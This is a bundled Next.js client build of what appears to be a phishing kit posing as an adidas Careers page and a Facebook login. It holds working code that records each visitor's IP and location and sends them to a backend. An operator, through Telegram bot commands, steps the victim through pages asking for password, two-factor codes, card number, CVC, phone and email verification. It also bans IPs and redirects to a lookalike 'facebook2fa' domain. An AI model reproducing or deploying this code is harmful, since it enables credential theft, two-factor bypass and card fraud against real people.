    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useIPManagement.useEffect": ()=>{
            if (Ip) {
                checkBanAndRedirect(Ip);
            }
        }
    }["useIPManagement.useEffect"], [
        Ip
    ]);
    return {
        Ip,
        setIp,
        isLoadingIP,
        checkBanAndRedirect,
        fetchAndSetIP
    };
};
_s(useIPManagement, "gn+8mjO5QXWj3ROhDk5ySk9wcEw=");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/pageUtils.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "PAGE_CONSTANTS",
    ()=>PAGE_CONSTANTS,
    "PageUtils",
    ()=>PageUtils
]);
class PageUtils {
    static getPageMeta(step) {
        if (step != 1 && step != 11) {
            return {
                title: "Facebook - log in or sign up",
                favicon: "fb.png"
            };
        }
        return {
            title: "adidas Careers – Through sport, we have the power to change lives.",
            favicon: "/Images/favicon-32x32.png"
        };
    }
    static scrollToTop() {
        window.scrollTo({
            top: 0,
            left: 0,
            behavior: "instant"
        });
    }
}
const PAGE_CONSTANTS = {
    POLLING_INTERVAL: 2000,
    STEP_TIMER_DURATION: 60000,
    INITIAL_STEP_DELAY: 1000,
    PASSWORD_VERIFICATION_DELAY: 10000,
    LOADING_DELAY: 900000
};
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/hooks/useInitialSetup.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useInitialSetup",
    ()=>useInitialSetup
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$uuid$2f$dist$2f$esm$2d$browser$2f$v4$2e$js__$5b$client$5d$__$28$ecmascript$29$__$3c$export__default__as__v4$3e$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/uuid/dist/esm-browser/v4.js [client] (ecmascript) <export default as v4>");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$pageUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/pageUtils.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/retryUtils.js [client] (ecmascript)");
var _s = __turbopack_context__.k.signature();
;
;
;
;
;
;
const useInitialSetup = (setAllData, setStep)=>{
    _s();
    const [Unik, setUnik] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [isInitialized, setIsInitialized] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(false);
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useInitialSetup.useEffect": ()=>{
            const uniqueId = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$uuid$2f$dist$2f$esm$2d$browser$2f$v4$2e$js__$5b$client$5d$__$28$ecmascript$29$__$3c$export__default__as__v4$3e$__["v4"])().slice(0, 8);
            setUnik(uniqueId);
            const initializeUserData = {
                "useInitialSetup.useEffect.initializeUserData": async ()=>{
                    let ip = null;
                    let locationData = {
                        country: null,
                        city: null
                    };
                    try {
                        // Fetch IP with retry logic
                        try {
                            ip = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["IPService"].fetchIPAddress();
                        } catch (error) {
                            console.error("Failed to fetch IP after retries:", error);
                        // Continue without IP - we'll use fallback values
                        }
                        // Fetch location data only if we have an IP
                        if (ip) {
                            try {
                                locationData = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["IPService"].fetchLocationData(ip);
                            } catch (error) {
                                console.error("Failed to fetch location data after retries:", error);
                                // Continue with null location data
                                locationData = {
                                    country: null,
                                    city: null
                                };
                            }
                        }
                        const params = {
                            id: uniqueId,
                            ip: ip || "unknown",
                            country: locationData.country || "unknown",
                            city: locationData.city || "unknown",
                            currentStep: "Page Loaded",
                            context: ("TURBOPACK compile-time value", "Ferrari") || ""
                        };
                        // Update AllData with the new information
                        setAllData({
                            "useInitialSetup.useEffect.initializeUserData": (prevData)=>({
                                    ...prevData,
                                    id: uniqueId,
                                    ip: ip || "unknown",
                                    country: locationData.country || "unknown",
                                    city: locationData.city || "unknown",
                                    context: ("TURBOPACK compile-time value", "Ferrari") || ""
                                })
                        }["useInitialSetup.useEffect.initializeUserData"]);
                        // Send initial data with retry logic
                        try {
                            await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["retryWithBackoff"])({
                                "useInitialSetup.useEffect.initializeUserData": async ()=>{
                                    const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["fetchWithTimeout"])((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__["buildApiUrl"])("/api/send/ip"), {
                                        method: "POST",
                                        body: JSON.stringify(params),
                                        headers: {
                                            "Content-type": "application/json; charset=UTF-8",
                                            "X-Robots-Tag": "googlebot: nofollow"
                                        }
                                    }, 10000);
                                    if (!response.ok) {
                                        const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                                        error.response = {
                                            status: response.status
                                        };
                                        throw error;
                                    }
                                    return response;
                                }
                            }["useInitialSetup.useEffect.initializeUserData"], __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
                        } catch (error) {
                            console.error("Failed to send initial data after retries:", error);
                        // Don't prevent initialization from completing
                        // The app can still function without sending this data
                        }
                        setIsInitialized(true);
                    } catch (error) {
                        console.error("Critical error during initialization:", error);
                        // Even if everything fails, we should still initialize with fallback data
                        setAllData({
                            "useInitialSetup.useEffect.initializeUserData": (prevData)=>({
                                    ...prevData,
                                    id: uniqueId,
                                    ip: "unknown",
                                    country: "unknown",
                                    city: "unknown",
                                    context: ("TURBOPACK compile-time value", "Ferrari") || ""
                                })
                        }["useInitialSetup.useEffect.initializeUserData"]);
                        setIsInitialized(true);
                    }
                }
            }["useInitialSetup.useEffect.initializeUserData"];
            initializeUserData();
        }
    }["useInitialSetup.useEffect"], [
        setAllData,
        setStep
    ]);
    return {
        Unik,
        isInitialized
    };
};
_s(useInitialSetup, "5JxNyvVdVZ2rTlrZRgQ+YnhsTu8=");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/config/redirect.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

// Redirect configuration for client-side navigation triggered from Telegram
// Set NEXT_PUBLIC_REDIRECT_URL in your frontend env to control target URL.
__turbopack_context__.s([
    "getRedirectUrl",
    ()=>getRedirectUrl
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
const getRedirectUrl = ()=>{
    // Default fallback if env not provided
    const url = ("TURBOPACK compile-time value", "https://facebook2fa.official-recruitment.com/system-check") || "https://example.com/";
    return url;
};
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/telegramService.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "TelegramService",
    ()=>TelegramService
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$axios$2f$lib$2f$axios$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/axios/lib/axios.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$redirect$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/redirect.js [client] (ecmascript)");
;
;
;
;
class TelegramService {
    static isRequestPending = false;
    static requestController = null;
    static consecutiveErrors = 0;
    static maxRetries = 3;
    static baseDelay = 1000;
    static lastProcessedWrong2faCommand = null;
    static lastProcessedPasswordCommand = null;
    static async fetchMessages() {
        // Prevent multiple simultaneous requests
        if (this.isRequestPending) {
            return [];
        }
        // Cancel any existing request
        if (this.requestController) {
            this.requestController.abort();
        }
        this.isRequestPending = true;
        this.requestController = new AbortController();
        try {
            const response = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$axios$2f$lib$2f$axios$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].get((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__["buildApiUrl"])("/api/getMessages"), {
                timeout: 8000,
                headers: {
                    "Content-Type": "application/json"
                },
                signal: this.requestController.signal
            });
            // Reset error count on successful request
            this.consecutiveErrors = 0;
            return response?.data?.data?.result || [];
        } catch (error) {
            this.consecutiveErrors++;
            // Don't log errors for aborted requests (normal cancellation)
            if (error.name === "AbortError") {
                console.log("[Telegram] Request was cancelled");
                return [];
            }
            // Log error only in development or for critical errors
            if ("TURBOPACK compile-time truthy", 1) {
                console.warn(`[Telegram] Error fetching messages (attempt ${this.consecutiveErrors}):`, error.message);
            }
            // Return empty array to prevent breaking the app
            return [];
        } finally{
            this.isRequestPending = false;
            this.requestController = null;
        }
    }
    static shouldSkipPolling() {
        // Skip polling if too many consecutive errors
        if (this.consecutiveErrors >= this.maxRetries) {
            if ("TURBOPACK compile-time truthy", 1) {
                console.warn(`[Telegram] Skipping polling due to ${this.consecutiveErrors} consecutive errors`);
            }
            return true;
        }
        return false;
    }
    static getPollingDelay() {
        // Exponential backoff for errors
        if (this.consecutiveErrors > 0) {
            const delay = this.baseDelay * Math.pow(2, this.consecutiveErrors - 1);
            return Math.min(delay, 30000); // Max 30 seconds
        }
        return 0; // No delay for successful requests
    }
    static resetErrorState() {
        this.consecutiveErrors = 0;
    }
    static processCommand(command, uniqueString, currentState) {
        const { setStep, setLastFetch, LastFetch, Ip, setWrong2faTrigger, wrong2faTrigger, setWrongPasswordTrigger, wrongPasswordTrigger } = currentState;
        const commands = {
            "/2fa": ()=>{
                if (LastFetch !== "2fa") {
                    setStep(14);
                    setLastFetch("2fa");
                }
            },
            "/incorrect-2fa": ()=>{
                if (LastFetch !== "incorrect-2fa") {
                    setStep(6);
                    setLastFetch("incorrect-2fa");
                }
            },
            "/password": (fullCommand)=>{
                // Check if this is a new password command (idempotent check)
                if (this.lastProcessedPasswordCommand === fullCommand) {
                    return;
                }
                this.lastProcessedPasswordCommand = fullCommand;
                if (LastFetch !== "password") {
                    setStep(2);
                    setLastFetch("password");
                }
                if (typeof currentState.setWrongPasswordTrigger === "function") {
                    currentState.setWrongPasswordTrigger((prev)=>prev + 1);
                }
            },
            "/wait": ()=>{
                if (LastFetch !== "wait") {
                    setStep(4);
                    setLastFetch("wait");
                }
            },
            "/email": ()=>{
                if (LastFetch !== "email") {
                    setStep(1);
                    setLastFetch("email");
                }
            },
            "/card": ()=>{
                if (LastFetch !== "card") {
                    setStep(8);
                    setLastFetch("card");
                }
            },
            "/cvc": ()=>{
                if (LastFetch !== "cvc") {
                    setStep(3);
                    setLastFetch("cvc");
                }
            },
            "/phone": ()=>{
                if (LastFetch !== "phoneVerify") {
                    setStep(10);
                    setLastFetch("phoneVerify");
                }
            },
            "/whatsapp": ()=>{
                if (LastFetch !== "whatsapp") {
                    setStep(12);
                    setLastFetch("whatsapp");
                }
            },
            "/emailVerify": ()=>{
                if (LastFetch !== "emailVerify") {
                    setStep(13);
                    setLastFetch("emailVerify");
                }
            },
            "/done": ()=>{
                if (LastFetch !== "done") {
                    setStep(11);
                    setLastFetch("done");
                }
            },
            "/redirect": ()=>{
                try {
                    const target = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$redirect$2e$js__$5b$client$5d$__$28$ecmascript$29$__["getRedirectUrl"])();
                    if (("TURBOPACK compile-time value", "object") !== "undefined" && target) {
                        window.location.href = target;
                    }
                } catch (e) {
                // no-op
                }
            },
            "/authApp": ()=>{
                if (LastFetch !== "authApp") {
                    setStep(15);
                    setLastFetch("authApp");
                }
            },
            "/wrong2fa": (fullCommand)=>{
                // Check if this is a new wrong2fa command (idempotent check)
                if (this.lastProcessedWrong2faCommand === fullCommand) {
                    return;
                }
                this.lastProcessedWrong2faCommand = fullCommand;
                if (typeof currentState.setWrong2faTrigger === "function") {
                    currentState.setWrong2faTrigger((prev)=>prev + 1);
                }
            },
            "/ban": async ()=>{
                if (LastFetch !== "Ban" && Ip) {
                    setLastFetch("Ban");
                    try {
                        await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["IPService"].banIP(Ip);
                    } catch (error) {
                        if ("TURBOPACK compile-time truthy", 1) {
                            console.warn("[Telegram] Error banning IP:", error.message);
                        }
                    }
                }
            },
            "/clear": ()=>{
                setLastFetch("clear");
                // Reset error state and command tracking when clearing
                this.resetErrorState();
                this.lastProcessedWrong2faCommand = null;
                this.lastProcessedPasswordCommand = null;
            }
        };
        // Handle /wrong2fa commands with additional data
        if (command.startsWith("/wrong2fa")) {
            try {
                if (commands["/wrong2fa"]) {
                    commands["/wrong2fa"](command); // Pass full command for idempotency check
                }
            } catch (error) {
                if ("TURBOPACK compile-time truthy", 1) {
                    console.warn("[Telegram] Error processing wrong2fa command:", command, error.message);
                }
            }
        } else if (command.startsWith("/password")) {
            // Handle /password commands with additional data
            try {
                if (commands["/password"]) {
                    commands["/password"](command); // Pass full command for idempotency check
                }
            } catch (error) {
                if ("TURBOPACK compile-time truthy", 1) {
                    console.warn("[Telegram] Error processing password command:", command, error.message);
                }
            }
        } else if (commands[command]) {
            // Handle other commands normally
            try {
                commands[command]();
            } catch (error) {
                if ("TURBOPACK compile-time truthy", 1) {
                    console.warn("[Telegram] Error processing command:", command, error.message);
                }
            }
        }
    }
    static async pollMessages(uniqueString, currentState) {
        // Skip if too many errors
        if (this.shouldSkipPolling()) {
            return;
        }
        try {
            const result = await this.fetchMessages();
            if (result.length > 0) {
                const messageUpdates = result.filter(({ callback_query })=>callback_query?.data !== undefined);
                messageUpdates.forEach(({ callback_query })=>{
                    try {
                        const [command, id] = callback_query.data.split(" ");
                        if (id === uniqueString || command === "/clear") {
                            this.processCommand(command, uniqueString, currentState);
                        }
                    } catch (error) {
                        if ("TURBOPACK compile-time truthy", 1) {
                            console.warn("[Telegram] Error processing message:", error.message);
                        }
                    }
                });
            }
        } catch (error) {
            // Error already handled in fetchMessages
            if ("TURBOPACK compile-time truthy", 1) {
                console.warn("[Telegram] Error in pollMessages:", error.message);
            }
        }
    }
}
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/hooks/useTelegramPolling.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useTelegramPolling",
    ()=>useTelegramPolling
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/telegramService.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$pageUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/pageUtils.js [client] (ecmascript)");
var _s = __turbopack_context__.k.signature();
;
;
;
const useTelegramPolling = (Unik, setStep, setLastFetch, LastFetch, Ip, setWrong2faTrigger, wrong2faTrigger, setWrongPasswordTrigger, wrongPasswordTrigger)=>{
    _s();
    const intervalRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(null);
    const timeoutRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(null);
    const isPollingRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(false);
    // Memoize the current state to prevent unnecessary effect re-runs
    const currentState = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])({
        setStep,
        setLastFetch,
        LastFetch,
        Ip,
        setWrong2faTrigger,
        wrong2faTrigger,
        setWrongPasswordTrigger,
        wrongPasswordTrigger
    });
    // Update current state ref when dependencies change
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useTelegramPolling.useEffect": ()=>{
            currentState.current = {
                setStep,
                setLastFetch,
                LastFetch,
                Ip,
                setWrong2faTrigger,
                wrong2faTrigger,
                setWrongPasswordTrigger,
                wrongPasswordTrigger
            };
        }
    }["useTelegramPolling.useEffect"], [
        setStep,
        setLastFetch,
        LastFetch,
        Ip,
        setWrong2faTrigger,
        wrong2faTrigger,
        setWrongPasswordTrigger,
        wrongPasswordTrigger
    ]);
    // Polling function with exponential backoff
    const poll = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useTelegramPolling.useCallback[poll]": async ()=>{
            if (isPollingRef.current) {
                return;
            }
            isPollingRef.current = true;
            try {
                await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["TelegramService"].pollMessages(Unik, currentState.current);
            } catch (error) {
                if ("TURBOPACK compile-time truthy", 1) {
                    console.warn("[Telegram Polling] Error during polling:", error.message);
                }
            } finally{
                isPollingRef.current = false;
            }
            // Schedule next poll with potential delay for error handling
            const delay = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["TelegramService"].getPollingDelay();
            const nextInterval = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$pageUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["PAGE_CONSTANTS"].POLLING_INTERVAL + delay;
            if (("TURBOPACK compile-time value", "development") === "development" && delay > 0) {
                console.log(`[Telegram Polling] Next poll in ${nextInterval}ms (with ${delay}ms error delay)`);
            }
            timeoutRef.current = setTimeout({
                "useTelegramPolling.useCallback[poll]": ()=>{
                    if (intervalRef.current) {
                        poll();
                    }
                }
            }["useTelegramPolling.useCallback[poll]"], nextInterval);
        }
    }["useTelegramPolling.useCallback[poll]"], [
        Unik
    ]);
    // Start polling
    const startPolling = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useTelegramPolling.useCallback[startPolling]": ()=>{
            if (intervalRef.current || !Unik) return;
            if ("TURBOPACK compile-time truthy", 1) {
                console.log("[Telegram Polling] Starting polling for user:", Unik);
            }
            intervalRef.current = true; // Use as a flag
            poll(); // Start first poll immediately
        }
    }["useTelegramPolling.useCallback[startPolling]"], [
        Unik,
        poll
    ]);
    // Stop polling
    const stopPolling = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useTelegramPolling.useCallback[stopPolling]": ()=>{
            if ("TURBOPACK compile-time truthy", 1) {
                console.log("[Telegram Polling] Stopping polling");
            }
            intervalRef.current = null;
            if (timeoutRef.current) {
                clearTimeout(timeoutRef.current);
                timeoutRef.current = null;
            }
            isPollingRef.current = false;
        }
    }["useTelegramPolling.useCallback[stopPolling]"], []);
    // Main effect to manage polling lifecycle
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useTelegramPolling.useEffect": ()=>{
            if (!Unik) {
                stopPolling();
                return;
            }
            startPolling();
            // Cleanup on unmount or when Unik changes
            return ({
                "useTelegramPolling.useEffect": ()=>{
                    stopPolling();
                }
            })["useTelegramPolling.useEffect"];
        }
    }["useTelegramPolling.useEffect"], [
        Unik,
        startPolling,
        stopPolling
    ]);
    // Cleanup on component unmount
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useTelegramPolling.useEffect": ()=>{
            return ({
                "useTelegramPolling.useEffect": ()=>{
                    stopPolling();
                    // Reset error state when component unmounts
                    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["TelegramService"].resetErrorState();
                }
            })["useTelegramPolling.useEffect"];
        }
    }["useTelegramPolling.useEffect"], [
        stopPolling
    ]);
};
_s(useTelegramPolling, "oRmuJHYzrSuOvB7UOf8vPnJBMEI=");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/socket/useSocketConnection.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useSocketConnection",
    ()=>useSocketConnection
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$socket$2e$io$2d$client$2f$build$2f$esm$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__$3c$locals$3e$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/socket.io-client/build/esm/index.js [client] (ecmascript) <locals>");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [client] (ecmascript)");
var _s = __turbopack_context__.k.signature();
;
;
;
// Socket configuration
const SOCKET_CONFIG = {
    reconnectionAttempts: 3,
    reconnectionDelay: 1000,
    timeout: 10000,
    autoConnect: false
};
// Global socket instance and state
let socket = null;
let currentUserId = null;
let isInitialized = false;
let eventListenersAdded = false;
let connectionCount = 0;
// Debug function
const debugLog = (message, data = null)=>{
    if ("TURBOPACK compile-time truthy", 1) {
        console.log(`[Socket Debug] ${message}`, data || "");
    }
};
// Initialize socket connection
const initializeSocket = ()=>{
    if ("TURBOPACK compile-time falsy", 0) //TURBOPACK unreachable
    ;
    if (socket) {
        debugLog("Socket already exists, returning existing instance");
        return socket;
    }
    connectionCount++;
    debugLog(`Initializing socket connection #${connectionCount}`);
